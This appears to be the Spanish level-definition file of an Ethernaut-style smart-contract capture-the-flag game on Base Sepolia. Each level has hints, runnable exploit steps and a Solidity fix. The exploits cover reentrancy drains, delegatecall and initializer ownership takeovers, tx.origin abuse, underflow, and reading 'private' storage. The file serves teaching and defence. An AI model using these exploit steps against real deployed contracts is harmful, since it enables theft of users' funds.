// Contenido de los retos: textos, cómo se crea cada instancia, pistas, solución ejecutable,
// cómo protegerse y cómo se comprueba si está resuelto.
// ctx (lo pasa app.js): { me, inst, signer, read, level(abi?), deploy(name,args,value),
//                         attacker(name), tx(promise, etiqueta), eth(str), rand32(), readSlot(n) }

const DEAD = "0x000000000000000000000000000000000000dEaD";
// Delegate ya desplegado en Base Sepolia (sin estado relevante: sirve para todas las instancias)
const DELEGATE_HELPER = "0xC25f7Efd6C838C2B0181aa313e9CEa51F24b1E9e";
const eq = (a, b) => a && b && a.toLowerCase() === b.toLowerCase();
const ownerCheck = async (c) => { const o = await c.level().owner(); return { ok: eq(o, c.me), txt: `owner = ${eq(o, c.me) ? "tú" : c.short(o)}` }; };

window.CTF_LEVELS = [
  {
    key: "Fallback", diff: "easy", cat: "Control de acceso",
    obj: "Hazte con la propiedad del contrato y vacía todo su saldo.",
    intro: "Un contrato de “contribuciones”: quien más aporta se convierte en dueño. Parece justo… hasta que miras la función que recibe ETH directamente.",
    mark: ["require(msg.value > 0 && contributions[msg.sender] > 0);"],
    abi: ["function owner() view returns (address)", "function contributions(address) view returns (uint256)",
          "function contribute() payable", "function withdraw()"],
    tools: [{ type: "sendEth", label: "Enviar ETH directamente al contrato (dispara receive)", ph: "0.00001" }],
    hints: [
      "¿Qué funciones cambian el owner? Hay más de una.",
      "contribute() exige superar 1000 ETH de aportación… pero receive() solo pide que hayas aportado algo (> 0).",
      "Aporta una cantidad mínima con contribute() y después envía ETH directamente al contrato, sin llamar a ninguna función.",
    ],
    solution: {
      text: "La función <code>receive()</code> convierte en owner a cualquiera que envíe ETH y tenga alguna contribución previa. Basta con contribuir 1 vez con una cantidad mínima, enviar ETH “a pelo” y, ya como owner, llamar a <code>withdraw()</code>.",
      steps: [
        { label: "Contribuir 0.00001 ETH", run: async (c) => { await c.tx(c.level().contribute({ value: c.eth("0.00001") }), "contribute()"); return "Ya tienes contribución > 0"; } },
        { label: "Enviar 0.00001 ETH directamente (receive)", run: async (c) => { await c.tx(c.signer.sendTransaction({ to: c.inst, value: c.eth("0.00001") }), "receive()"); return "Ahora eres owner"; } },
        { label: "Vaciar el contrato con withdraw()", run: async (c) => { await c.tx(c.level().withdraw(), "withdraw()"); return "Saldo del contrato → 0"; } },
      ],
    },
    fix: {
      text: "Nunca cambies permisos en funciones de “recepción” de dinero. La propiedad debe cambiar solo por una función explícita protegida (por ejemplo <code>Ownable</code> de OpenZeppelin con transferencia en dos pasos).",
      code: `receive() external payable {
    // Solo acepta el pago. Nada de tocar el owner aquí.
    contributions[msg.sender] += msg.value;
}`,
      real: "Muchos contratos “de juguete” y esquemas piramidales de 2016-2018 perdieron los fondos por lógicas de propiedad escondidas en el fallback.",
    },
    check: async (c) => { const o = await c.level().owner(); const b = await c.read.getBalance(c.inst);
      return { ok: eq(o, c.me) && b === 0n, txt: `owner = ${eq(o, c.me) ? "tú" : c.short(o)} · saldo = ${c.fmt(b)} ETH` }; },
  },

  {
    key: "Fallout", diff: "easy", cat: "Control de acceso",
    obj: "Hazte con la propiedad del contrato.",
    intro: "El autor quiso escribir un constructor al estilo antiguo (una función con el nombre del contrato)… y se equivocó en una letra.",
    mark: ["function Fal1out() public payable"],
    abi: ["function owner() view returns (address)", "function Fal1out() payable", "function allocate() payable"],
    hints: [
      "Lee con lupa el nombre del “constructor”.",
      "Fal1out lleva un 1 en lugar de una l. No es un constructor: es una función pública más.",
    ],
    solution: {
      text: "<code>Fal1out()</code> no es el constructor (el nombre no coincide), así que nunca se ejecutó al desplegar y cualquiera puede llamarla para ponerse como owner.",
      steps: [{ label: "Llamar a Fal1out()", run: async (c) => { await c.tx(c.level().Fal1out(), "Fal1out()"); return "Eres owner"; } }],
    },
    fix: {
      text: "Usa siempre la palabra clave <code>constructor</code> (obligatoria desde Solidity 0.5) y revisa los nombres con herramientas de análisis estático como Slither.",
      code: `constructor() payable {
    owner = payable(msg.sender);
    allocations[owner] = msg.value;
}`,
      real: "Rubixi (2016): renombraron el contrato pero no la función-constructor, y cualquiera pudo hacerse dueño y llevarse las comisiones.",
    },
    check: async (c) => { const o = await c.level().owner(); return { ok: eq(o, c.me), txt: `owner = ${eq(o, c.me) ? "tú" : c.short(o)}` }; },
  },

  {
    key: "Telephone", diff: "easy", cat: "tx.origin", attacker: "TelephoneAttacker",
    obj: "Hazte con la propiedad del contrato.",
    intro: "El contrato solo deja cambiar el owner si la llamada “no viene directamente de una persona”. ¿Cómo se comprueba eso?",
    mark: ["if (tx.origin != msg.sender)"],
    abi: ["function owner() view returns (address)", "function changeOwner(address _owner)"],
    hints: [
      "tx.origin es la cartera que firmó la transacción. msg.sender es quien llama directamente.",
      "Si llamas desde tu cartera, ambos coinciden. Necesitas un intermediario.",
      "Despliega un contrato que llame a changeOwner(tu dirección) por ti.",
    ],
    solution: {
      text: "Pasando por un contrato intermedio, <code>tx.origin</code> (tu cartera) y <code>msg.sender</code> (el contrato) son distintos y la condición se cumple.",
      steps: [
        { label: "Desplegar TelephoneAttacker", run: async (c) => { await c.deploy("TelephoneAttacker"); return "Atacante desplegado"; } },
        { label: "attack(instancia, tu dirección)", run: async (c) => { await c.tx(c.attacker("TelephoneAttacker").attack(c.inst, c.me), "attack()"); return "Eres owner"; } },
      ],
    },
    fix: {
      text: "No uses <code>tx.origin</code> para autorizar nada. Usa <code>msg.sender</code>. Un contrato malicioso al que llames puede reenviar tu tx.origin a cualquier otro contrato (phishing).",
      code: `function changeOwner(address _owner) public {
    require(msg.sender == owner, "no autorizado");
    owner = _owner;
}`,
      real: "Carteras que autorizaban con tx.origin han sido vaciadas haciendo que su dueño interactúe con un contrato trampa.",
    },
    check: async (c) => { const o = await c.level().owner(); return { ok: eq(o, c.me), txt: `owner = ${eq(o, c.me) ? "tú" : c.short(o)}` }; },
  },

  {
    key: "Token", diff: "easy", cat: "Aritmética",
    obj: "Empiezas con 20 tokens. Consigue una cantidad enorme.",
    intro: "Un token sencillo. La comprobación de saldo parece correcta… pero ¿qué pasa al restar en un entero sin signo?",
    mark: ["require(balances[msg.sender] - _value >= 0);", "unchecked {"],
    spawn: { args: () => [21_000_000n], setup: (c) => ({ sig: "function transfer(address,uint256)", args: [c.me, 20n] }) },
    abi: ["function balanceOf(address) view returns (uint256)", "function transfer(address _to, uint256 _value) returns (bool)"],
    hints: [
      "Un uint256 nunca es negativo. ¿Qué vale 20 - 21 en un uint?",
      "Sin comprobación, 20 - 21 da la vuelta y se convierte en 2²⁵⁶ - 1.",
      "Transfiere 21 tokens a cualquier dirección.",
    ],
    solution: {
      text: "<code>balances[msg.sender] - _value >= 0</code> es siempre verdadero con uint. Si transfieres más de lo que tienes, la resta desborda (underflow) y tu saldo pasa a ser gigantesco.",
      steps: [{ label: "transfer(0x…dEaD, 21)", run: async (c) => { await c.tx(c.level().transfer(DEAD, 21n), "transfer()"); return "Saldo desbordado"; } }],
    },
    fix: {
      text: "Desde Solidity 0.8 la aritmética revierte al desbordar: no uses <code>unchecked</code> en operaciones con saldos y valida explícitamente.",
      code: `function transfer(address _to, uint256 _value) public returns (bool) {
    require(balances[msg.sender] >= _value, "saldo insuficiente");
    balances[msg.sender] -= _value; // 0.8+: revierte si desborda
    balances[_to] += _value;
    return true;
}`,
      real: "BeautyChain (BEC, abril de 2018): un desbordamiento en batchTransfer permitió crear cantidades astronómicas de tokens y varios exchanges suspendieron su negociación.",
    },
    check: async (c) => { const b = await c.level().balanceOf(c.me); return { ok: b > 20n, txt: `tus tokens = ${b.toString()}` }; },
  },

  {
    key: "Vault", diff: "easy", cat: "Datos “privados”",
    obj: "Abre la caja fuerte: consigue que locked sea false.",
    intro: "La contraseña está guardada en una variable private. Nadie puede leerla… ¿o sí?",
    mark: ["bytes32 private password;"],
    spawn: { args: (c) => [c.secret("vault")] },
    abi: ["function locked() view returns (bool)", "function unlock(bytes32 _password)"],
    tools: [{ type: "readSlot", slot: 1, label: "Leer el slot 1 del almacenamiento" }],
    hints: [
      "private solo impide que OTROS CONTRATOS lean la variable. La blockchain es pública.",
      "Cada variable ocupa un “slot” de almacenamiento: locked está en el 0 y password en el 1.",
      "Lee el slot 1 y pásalo tal cual a unlock().",
    ],
    solution: {
      text: "Todo el almacenamiento de un contrato es legible por cualquiera con <code>eth_getStorageAt</code>. La contraseña está en el slot 1.",
      steps: [
        { label: "Leer slot 1", run: async (c) => { const v = await c.readSlot(1); c.memo.pw = v; return "Contraseña: " + v + c.asText(v); } },
        { label: "unlock(contraseña leída)", run: async (c) => { const v = c.memo.pw || await c.readSlot(1); await c.tx(c.level().unlock(v), "unlock()"); return "Caja abierta"; } },
      ],
    },
    fix: {
      text: "No guardes secretos en la cadena, ni siquiera cifrados con una clave que también esté en la cadena. Si necesitas una contraseña, guarda solo su hash y usa esquemas commit-reveal.",
      code: `bytes32 public immutable passwordHash; // solo el hash

function unlock(string calldata pw) public {
    require(keccak256(bytes(pw)) == passwordHash, "no");
    locked = false;
}`,
      real: "Juegos de azar on-chain han sido explotados leyendo semillas “privadas” directamente del almacenamiento.",
    },
    check: async (c) => { const l = await c.level().locked(); return { ok: l === false, txt: `locked = ${l}` }; },
  },

  {
    key: "Reentrance", diff: "hard", cat: "Reentrada", attacker: "ReentranceAttacker",
    obj: "Roba todo el ETH del contrato (déjalo a 0).",
    intro: "Un banco sencillo: depositas y retiras. Pero envía el dinero ANTES de apuntar que ya lo has retirado.",
    mark: ["(bool result,) = msg.sender.call{value: _amount}(\"\");", "balances[msg.sender] -= _amount;"],
    spawn: { setup: () => ({ sig: "function donate(address)", args: [DEAD], value: "0.0001" }) },
    abi: ["function balanceOf(address) view returns (uint256)", "function donate(address _to) payable", "function withdraw(uint256 _amount)"],
    hints: [
      "Fíjate en el orden: primero envía el ETH y después resta el saldo.",
      "Cuando un contrato recibe ETH se ejecuta su receive(). ¿Y si desde ahí vuelves a llamar a withdraw()?",
      "Despliega un contrato que done algo, retire, y en su receive() vuelva a retirar mientras quede saldo.",
    ],
    solution: {
      text: "Al recibir el ETH, el contrato atacante vuelve a entrar en <code>withdraw()</code> antes de que se descuente su saldo, y repite hasta vaciar el banco.",
      steps: [
        { label: "Desplegar ReentranceAttacker", run: async (c) => { await c.deploy("ReentranceAttacker", [c.inst]); return "Atacante desplegado"; } },
        { label: "attack() con el mismo ETH que tiene el banco", run: async (c) => {
            const bal = await c.read.getBalance(c.inst); if (bal === 0n) return "El banco ya está vacío";
            await c.tx(c.attacker("ReentranceAttacker").attack({ value: bal, gasLimit: 400000n }), "attack()"); return "Banco vaciado"; } },
        { label: "collect(): recuperar el botín", run: async (c) => { await c.tx(c.attacker("ReentranceAttacker").collect(), "collect()"); return "ETH devuelto a tu cartera"; } },
      ],
    },
    fix: {
      text: "Sigue el patrón checks-effects-interactions (actualiza el estado ANTES de enviar dinero) y añade un guardián <code>nonReentrant</code> (ReentrancyGuard de OpenZeppelin).",
      code: `function withdraw(uint256 _amount) public nonReentrant {
    require(balances[msg.sender] >= _amount, "saldo insuficiente");
    balances[msg.sender] -= _amount;            // 1º efectos
    (bool ok,) = msg.sender.call{value: _amount}("");  // 2º interacción
    require(ok, "fallo al enviar");
}`,
      real: "The DAO (junio de 2016): una reentrada drenó unos 3,6 millones de ETH y acabó provocando la bifurcación de Ethereum (ETH / ETC).",
    },
    check: async (c) => { const b = await c.read.getBalance(c.inst); return { ok: b === 0n, txt: `saldo del contrato = ${c.fmt(b)} ETH` }; },
  },

  {
    key: "Delegation", diff: "med", cat: "delegatecall",
    obj: "Hazte con la propiedad del contrato Delegation.",
    intro: "Delegation reenvía cualquier llamada desconocida a otro contrato mediante delegatecall. ¿En qué almacenamiento se ejecuta ese código?",
    mark: ["address(delegate).delegatecall(msg.data);", "function pwn() public"],
    spawn: { args: () => [DELEGATE_HELPER] },
    abi: ["function owner() view returns (address)", "function pwn()"],
    hints: [
      "delegatecall ejecuta el código de otro contrato, pero con el almacenamiento del que llama.",
      "Delegate.pwn() escribe en el slot 0… y en Delegation el slot 0 es owner.",
      "Llama a pwn() en Delegation: no existe allí, cae en el fallback y se ejecuta por delegatecall.",
    ],
    solution: {
      text: "El fallback hace <code>delegatecall(msg.data)</code> sin filtrar. Enviando el selector de <code>pwn()</code>, se ejecuta <code>owner = msg.sender</code> sobre el almacenamiento de Delegation.",
      steps: [{ label: "Llamar a pwn() en Delegation", run: async (c) => {
        await c.tx(c.level(["function pwn()"]).pwn({ gasLimit: 100000n }), "pwn() vía fallback"); return "Eres owner"; } }],
    },
    fix: {
      text: "Nunca reenvíes <code>msg.data</code> arbitrario con delegatecall. Si usas proxies, usa implementaciones auditadas (OpenZeppelin) con disposición de almacenamiento compatible y funciones de inicialización protegidas.",
      code: `fallback() external payable {
    revert("funcion desconocida");
}`,
      real: "Parity Multisig (julio de 2017): un delegatecall a una librería permitió llamar a initWallet y robar unos 150.000 ETH.",
    },
    check: async (c) => { const o = await c.level().owner(); return { ok: eq(o, c.me), txt: `owner = ${eq(o, c.me) ? "tú" : c.short(o)}` }; },
  },

  {
    key: "Force", diff: "med", cat: "Supuestos sobre saldo", attacker: "ForceAttacker",
    obj: "Haz que el contrato tenga saldo (> 0).",
    intro: "Este contrato está vacío: sin receive, sin fallback, sin funciones payable. No puede recibir ETH… en teoría.",
    mark: ["contract Force {"],
    abi: [],
    hints: [
      "Hay formas de mover ETH que no ejecutan el código del destino.",
      "selfdestruct envía todo el saldo de un contrato a una dirección, sin preguntarle.",
    ],
    solution: {
      text: "Un contrato que se autodestruye con <code>selfdestruct(destino)</code> envía su saldo al destino por la fuerza. Aquí ocurre en el propio constructor.",
      steps: [{ label: "Desplegar ForceAttacker con 1 gwei", run: async (c) => { await c.deploy("ForceAttacker", [c.inst], c.eth("0.000000001")); return "ETH metido a la fuerza"; } }],
    },
    fix: {
      text: "Nunca bases la lógica en <code>address(this).balance</code>: puede subir sin pasar por tus funciones. Lleva tu propia contabilidad en una variable.",
      code: `uint256 public deposited; // contabilidad interna

function deposit() external payable {
    deposited += msg.value;
}`,
      real: "Juegos que esperaban un saldo exacto (por ejemplo “el que llegue a 10 ETH gana”) se rompieron enviándoles ETH por selfdestruct.",
    },
    check: async (c) => { const b = await c.read.getBalance(c.inst); return { ok: b > 0n, txt: `saldo = ${c.fmt(b)} ETH` }; },
  },

  {
    key: "King", diff: "hard", cat: "Denegación de servicio", attacker: "KingAttacker",
    obj: "Conviértete en rey y haz que nadie pueda destronarte nunca.",
    intro: "Quien pague más que el premio actual se convierte en rey, y el contrato paga al rey anterior. ¿Y si el rey anterior se niega a cobrar?",
    mark: ["payable(king).transfer(msg.value);"],
    spawn: { createValue: "0.00001" },
    abi: ["function _king() view returns (address)", "function prize() view returns (uint256)", "function owner() view returns (address)"],
    hints: [
      "Para coronar a alguien nuevo, King hace transfer() al rey actual. Si ese transfer falla, todo revierte.",
      "Un contrato puede rechazar ETH haciendo revert en su receive().",
      "Corónate con un contrato que rechace cualquier pago.",
    ],
    solution: {
      text: "Te coronas desde un contrato cuyo <code>receive()</code> revierte. Cuando alguien (incluido el dueño) intente destronarte, el <code>transfer</code> a tu contrato fallará y la operación entera revertirá.",
      steps: [
        { label: "Desplegar KingAttacker", run: async (c) => { await c.deploy("KingAttacker"); return "Atacante desplegado"; } },
        { label: "attack(): pagar el premio actual y coronarse", run: async (c) => {
            const p = await c.level().prize(); await c.tx(c.attacker("KingAttacker").attack(c.inst, { value: p, gasLimit: 150000n }), "attack()"); return "Trono bloqueado"; } },
      ],
    },
    fix: {
      text: "No hagas “push” de pagos dentro de la lógica crítica. Usa el patrón pull: apunta lo que se debe a cada uno y que lo retire cuando quiera.",
      code: `mapping(address => uint256) public pendiente;

receive() external payable {
    require(msg.value >= prize);
    pendiente[king] += msg.value; // el rey anterior retira después
    king = msg.sender;
    prize = msg.value;
}`,
      real: "King of the Ether Throne (2016): los pagos fallidos a ciertos reyes rompieron el juego y hubo que devolver fondos manualmente.",
    },
    // Resuelto si el dueño (que puede coronarse sin pagar) ya no puede recuperar el trono.
    check: async (c) => {
      const k = await c.level()._king(); const owner = await c.level().owner();
      try { await c.read.call({ from: owner, to: c.inst, value: 0n }); return { ok: false, txt: `rey = ${eq(k, c.me) ? "tú (pero se te puede destronar)" : c.short(k)}` }; }
      catch (e) {
        if (e.code !== "CALL_EXCEPTION") throw e;
        return { ok: !eq(k, owner), txt: `rey = ${c.short(k)} · el dueño ya no puede recuperarlo` }; }
    },
  },

  {
    key: "Elevator", diff: "med", cat: "Confianza en externos", attacker: "ElevatorAttacker",
    obj: "Llega al último piso: consigue que top sea true.",
    intro: "El ascensor pregunta al edificio (quien le llama) si un piso es el último. Y lo pregunta dos veces.",
    mark: ["Building building = Building(msg.sender);", "top = building.isLastFloor(floor);"],
    abi: ["function top() view returns (bool)", "function floor() view returns (uint256)"],
    hints: [
      "¿Quién implementa isLastFloor()? Quien llame a goTo().",
      "Nada obliga a que isLastFloor() devuelva siempre lo mismo.",
      "Devuelve false la primera vez y true la segunda.",
    ],
    solution: {
      text: "Tu contrato hace de “edificio” y responde <code>false</code> y luego <code>true</code>. El ascensor entra en el if y deja <code>top = true</code>.",
      steps: [
        { label: "Desplegar ElevatorAttacker", run: async (c) => { await c.deploy("ElevatorAttacker", [c.inst]); return "Atacante desplegado"; } },
        { label: "attack()", run: async (c) => { await c.tx(c.attacker("ElevatorAttacker").attack(), "attack()"); return "top = true"; } },
      ],
    },
    fix: {
      text: "No confíes en respuestas de contratos externos que no controlas, y no llames dos veces esperando el mismo resultado: guarda el valor en una variable. Si debe ser de solo lectura, decláralo <code>view</code> en la interfaz.",
      code: `bool last = building.isLastFloor(_floor); // una sola llamada
if (!last) {
    floor = _floor;
    top = false;
}`,
      real: "Muchos protocolos DeFi han sufrido manipulaciones por confiar en precios o respuestas de contratos externos (manipulación de oráculos).",
    },
    check: async (c) => { const t = await c.level().top(); return { ok: t === true, txt: `top = ${t}` }; },
  },

  {
    key: "Privacy", diff: "hard", cat: "Datos “privados”",
    obj: "Abre el contrato (locked = false).",
    intro: "Como Vault, pero la clave está escondida dentro de un array private y mezclada con otras variables. Hay que entender cómo se empaqueta el almacenamiento.",
    mark: ["bytes32[3] private data;", "require(_key == bytes16(data[2]));"],
    spawn: { args: (c) => [[c.rand32(), c.rand32(), c.rand32()]] },
    abi: ["function locked() view returns (bool)", "function unlock(bytes16 _key)"],
    tools: [{ type: "readSlot", slot: 5, label: "Leer el slot 5 del almacenamiento" }],
    hints: [
      "Slot 0: locked. Slot 1: ID. Slot 2: tres variables pequeñas empaquetadas juntas.",
      "data[0], data[1] y data[2] ocupan los slots 3, 4 y 5.",
      "bytes16(x) se queda con los 16 primeros bytes: 0x + los primeros 32 caracteres hex.",
    ],
    solution: {
      text: "La clave es <code>bytes16(data[2])</code>, que está en el slot 5. Se lee el slot y se recortan los 16 bytes altos.",
      steps: [
        { label: "Leer slot 5", run: async (c) => { const v = await c.readSlot(5); c.memo.key = v.slice(0, 34); return "data[2] = " + v + "  →  clave = " + c.memo.key; } },
        { label: "unlock(clave)", run: async (c) => { const k = c.memo.key || (await c.readSlot(5)).slice(0, 34); await c.tx(c.level().unlock(k), "unlock()"); return "Desbloqueado"; } },
      ],
    },
    fix: {
      text: "Igual que en Vault: <code>private</code> no es secreto. Nada que se guarde en la cadena lo es.",
      code: `// Guarda solo un compromiso (hash) y revela después:
bytes32 public immutable keyHash;

function unlock(bytes16 _key) public {
    require(keccak256(abi.encodePacked(_key)) == keyHash);
    locked = false;
}`,
      real: "Herramientas como cast storage o cualquier explorador permiten leer el almacenamiento de cualquier contrato.",
    },
    check: async (c) => { const l = await c.level().locked(); return { ok: l === false, txt: `locked = ${l}` }; },
  },

  {
    key: "Shop", diff: "med", cat: "Confianza en externos", attacker: "ShopAttacker",
    obj: "Compra el artículo por menos de su precio (price < 100).",
    intro: "La tienda pregunta al comprador cuánto ofrece. Comprueba la oferta… y luego vuelve a preguntar para fijar el precio final.",
    mark: ["if (_buyer.price() >= price && !isSold) {", "price = _buyer.price();"],
    abi: ["function price() view returns (uint256)", "function isSold() view returns (bool)"],
    hints: [
      "price() del comprador es view: no puede cambiar estado… pero sí puede LEER estado.",
      "Entre las dos llamadas, la tienda cambia isSold a true.",
      "Devuelve 101 si isSold es false y 0 si es true.",
    ],
    solution: {
      text: "El comprador mira <code>shop.isSold()</code>: antes de vender ofrece 101 (pasa la comprobación) y después ofrece 0, que es lo que se guarda como precio.",
      steps: [
        { label: "Desplegar ShopAttacker", run: async (c) => { await c.deploy("ShopAttacker", [c.inst]); return "Atacante desplegado"; } },
        { label: "attack()", run: async (c) => { await c.tx(c.attacker("ShopAttacker").attack({ gasLimit: 150000n }), "attack()"); return "Comprado por 0"; } },
      ],
    },
    fix: {
      text: "Llama una sola vez al contrato externo y reutiliza el valor. Que algo sea <code>view</code> no garantiza que devuelva siempre lo mismo.",
      code: `function buy() public {
    uint256 oferta = Buyer(msg.sender).price(); // una sola vez
    require(oferta >= price && !isSold);
    isSold = true;
    price = oferta;
}`,
      real: "La “reentrada de solo lectura” (read-only reentrancy) ha causado pérdidas en varios protocolos DeFi que leían precios de otros contratos a mitad de una operación.",
    },
    check: async (c) => { const p = await c.level().price(); return { ok: p < 100n, txt: `price = ${p.toString()}` }; },
  },

  {
    key: "GatekeeperTwo", diff: "hard", cat: "Supuestos sobre contratos", attacker: "GatekeeperTwoAttacker",
    obj: "Supera las tres puertas y regístrate como entrant.",
    intro: "Tres comprobaciones: llamar desde un contrato, que ese contrato “no tenga código” y una clave calculada con XOR.",
    mark: ["require(msg.sender != tx.origin);", "x := extcodesize(caller())", "== type(uint64).max"],
    abi: ["function entrant() view returns (address)"],
    hints: [
      "Puerta 1: tienes que llamar desde un contrato.",
      "Puerta 2: mientras un contrato se está construyendo, su código todavía no existe (extcodesize = 0).",
      "Puerta 3: si a ^ b = todo unos, entonces b = a ^ todo unos. a depende de la dirección del atacante.",
    ],
    solution: {
      text: "Todo ocurre en el <code>constructor</code> del atacante: es un contrato (puerta 1), aún no tiene código (puerta 2) y calcula la clave con su propia dirección (puerta 3).",
      steps: [{ label: "Desplegar GatekeeperTwoAttacker", run: async (c) => { await c.deploy("GatekeeperTwoAttacker", [c.inst]); return "Dentro"; } }],
    },
    fix: {
      text: "<code>extcodesize == 0</code> no demuestra que quien llama sea una persona: falla durante la construcción. OpenZeppelin eliminó <code>isContract()</code> en su v5 precisamente por este mal uso.",
      code: `// Si de verdad necesitas una EOA (desaconsejado):
require(msg.sender == tx.origin, "solo EOAs");
// Mejor: diseña el contrato para que no importe quién llama.`,
      real: "Varios mints de NFTs que bloqueaban contratos con extcodesize fueron acaparados por bots que minteaban desde el constructor.",
    },
    check: async (c) => { const e = await c.level().entrant(); return { ok: eq(e, c.me), txt: `entrant = ${eq(e, c.me) ? "tú" : c.short(e)}` }; },
  },

  {
    key: "Registry", diff: "med", cat: "Control de acceso",
    obj: "Hazte con la propiedad del contrato.",
    intro: "Un registro de operadores “de nueva generación”: solo los managers pueden cambiar al dueño. La idea es buena… pero mira cómo se entra en la lista de managers.",
    mark: ["function enroll() external {", "managers[msg.sender] = true;"],
    abi: ["function owner() view returns (address)", "function managers(address) view returns (bool)", "function enroll()", "function setOwner(address _owner)"],
    hints: [
      "setOwner() exige ser manager. ¿Y cómo te conviertes en manager?",
      "enroll() te apunta como manager sin comprobar absolutamente nada.",
      "Llama a enroll() y luego a setOwner(tu dirección).",
    ],
    solution: {
      text: "El control de acceso está roto: <code>enroll()</code> debería ser una lista blanca cerrada, pero deja que cualquiera se convierta en manager. Una vez eres manager, <code>setOwner()</code> es tuyo. Es la escalada de privilegios que ha vaciado varios protocolos recientes: una función crítica a la que le falta el modifier correcto.",
      steps: [
        { label: "enroll(): auto-ascenderse a manager", run: async (c) => { await c.tx(c.level().enroll(), "enroll()"); return "Ya eres manager"; } },
        { label: "setOwner(tu dirección)", run: async (c) => { await c.tx(c.level().setOwner(c.me), "setOwner()"); return "Eres owner"; } },
      ],
    },
    fix: {
      text: "Protege TODA función que cambie permisos o estado crítico con un control de acceso explícito (<code>onlyOwner</code>, <code>AccessControl</code> de OpenZeppelin con roles). La alta en una lista blanca debe hacerla alguien ya autorizado, nunca el propio interesado.",
      code: `function enroll(address who) external onlyOwner {
    managers[who] = true; // solo el owner da de alta managers
}`,
      real: "Muchos hackeos de 2023-2024 (p. ej. funciones de upgrade o de mint sin proteger) se reducen a esto: una función potente a la que le faltaba el control de acceso.",
    },
    check: ownerCheck,
  },

  {
    key: "CoinFlip", diff: "hard", cat: "Aleatoriedad", attacker: "CoinFlipAttacker",
    obj: "Acierta la moneda 10 veces seguidas (wins ≥ 10).",
    intro: "Un “casino” on-chain: adivina cara o cruz. El resultado es aleatorio… salvo que el azar salga de un dato que cualquiera puede leer antes de apostar.",
    mark: ["uint256 blockValue = uint256(blockhash(block.number - 1));", "bool side = (blockValue / FACTOR) == 1;"],
    abi: ["function wins() view returns (uint256)", "function flip(bool guess) returns (bool)"],
    hints: [
      "El resultado depende de blockhash(block.number - 1). ¿Es eso secreto?",
      "Cualquier contrato puede leer ese mismo blockhash en la misma transacción y calcular el resultado antes de apostar.",
      "Despliega un contrato que calcule el lado correcto con la misma fórmula y apueste siempre a ganador.",
    ],
    solution: {
      text: "El “azar” es <code>blockhash(block.number - 1)</code>, un valor público. El contrato atacante lo lee, calcula el lado ganador con la misma fórmula y apuesta acertando siempre. Como todo pasa en la misma transacción, encadena las 10 victorias de golpe.",
      steps: [
        { label: "Desplegar CoinFlipAttacker", run: async (c) => { await c.deploy("CoinFlipAttacker", [c.inst]); return "Atacante desplegado"; } },
        { label: "attack(10): ganar 10 veces seguidas", run: async (c) => { await c.tx(c.attacker("CoinFlipAttacker").attack(10n, { gasLimit: 500000n }), "attack()"); return "10 victorias encadenadas"; } },
      ],
    },
    fix: {
      text: "Nunca uses datos de bloque (<code>blockhash</code>, <code>block.timestamp</code>, <code>block.prevrandao</code>) como fuente de azar: son públicos y, en parte, manipulables por los validadores. Usa un oráculo verificable como <b>Chainlink VRF</b>.",
      code: `// Aleatoriedad verificable fuera de la cadena (Chainlink VRF):
function fulfillRandomWords(uint256, uint256[] memory random) internal override {
    bool side = random[0] % 2 == 0; // número impredecible y comprobable
    // ...
}`,
      real: "Loterías, sorteos de NFTs y juegos han sido vaciados prediciendo el “azar” de bloque. Sigue pasando en 2023-2024 con contratos que tiran de block.prevrandao.",
    },
    check: async (c) => { const w = await c.level().wins(); return { ok: w >= 10n, txt: `victorias seguidas = ${w.toString()}` }; },
  },

  {
    key: "Stake", diff: "hard", cat: "Initializer sin proteger",
    obj: "Toma el control del contrato y vacía sus fondos.",
    intro: "Un vault de staking recién desplegado con el patrón “actualizable”: el constructor no fija el dueño, se supone que alguien llamará a initialize() justo después. ¿Y si nadie lo hizo todavía?",
    mark: ["function initialize(address _owner) external {", "constructor() payable {"],
    spawn: { createValue: "0.00001" },
    abi: ["function owner() view returns (address)", "function initialize(address _owner)", "function emergencyWithdraw(address to)", "function staked(address) view returns (uint256)"],
    hints: [
      "¿Quién es el owner ahora mismo? Léelo: nadie lo ha fijado.",
      "initialize() es público y solo se puede llamar una vez… y aún no se ha llamado.",
      "Llama tú a initialize(tu dirección) y luego a emergencyWithdraw(tu dirección).",
    ],
    solution: {
      text: "El contrato se desplegó <b>sin inicializar</b>: el owner vale address(0). <code>initialize()</code> es público y nadie se adelantó, así que el primero que lo llame se queda de dueño y puede usar <code>emergencyWithdraw</code> para llevarse todo.",
      steps: [
        { label: "initialize(tu dirección): quedarte de owner", run: async (c) => { await c.tx(c.level().initialize(c.me), "initialize()"); return "Eres owner"; } },
        { label: "emergencyWithdraw(tu dirección): vaciar el vault", run: async (c) => { await c.tx(c.level().emergencyWithdraw(c.me), "emergencyWithdraw()"); return "Fondos retirados"; } },
      ],
    },
    fix: {
      text: "Protege los initializers: usa el patrón <code>initializer</code> de OpenZeppelin (que impide llamadas repetidas), <b>desactiva el initializer en la implementación</b> con <code>_disableInitializers()</code> en el constructor, e inicializa de forma atómica al desplegar el proxy para que nadie pueda adelantarse (front-running).",
      code: `constructor() {
    _disableInitializers(); // la implementación nunca queda inicializable
}

function initialize(address _owner) external initializer {
    owner = _owner;
}`,
      real: "Initializers sin proteger están detrás de numerosos incidentes de contratos proxy en 2022-2024: un atacante inicializa la implementación o se adelanta a la inicialización legítima y toma el control.",
    },
    check: async (c) => { const o = await c.level().owner(); const b = await c.read.getBalance(c.inst);
      return { ok: eq(o, c.me) && b === 0n, txt: `owner = ${eq(o, c.me) ? "tú" : c.short(o)} · saldo = ${c.fmt(b)} ETH` }; },
  },

  {
    key: "Airdrop", diff: "hard", cat: "Firmas",
    obj: "Reclama el airdrop sin tener ninguna firma válida.",
    intro: "Para cobrar el airdrop hay que presentar una firma del equipo sobre tu dirección. Suena seguro… hasta que miras qué pasa cuando la firma es inválida.",
    mark: ["address public signer; // BUG: nunca se asigna -> queda en address(0)", "require(recovered == signer, \"firma invalida\");"],
    abi: ["function signer() view returns (address)", "function claimed(address) view returns (bool)", "function claims() view returns (uint256)", "function claim(uint8 v, bytes32 r, bytes32 s)"],
    hints: [
      "Lee signer(). ¿Qué dirección devuelve?",
      "El equipo olvidó asignar signer en el constructor, así que vale address(0).",
      "ecrecover, ante una firma inválida (v fuera de 27/28), devuelve address(0)… que es justo lo que vale signer. Falta el require(recuperado != address(0)).",
    ],
    solution: {
      text: "Dos fallos a la vez: <code>signer</code> se quedó en address(0) y falta comprobar que <code>ecrecover</code> no devuelva address(0). Una firma “basura” (por ejemplo v = 0) hace que ecrecover devuelva 0, que coincide con el signer, y el require pasa.",
      steps: [
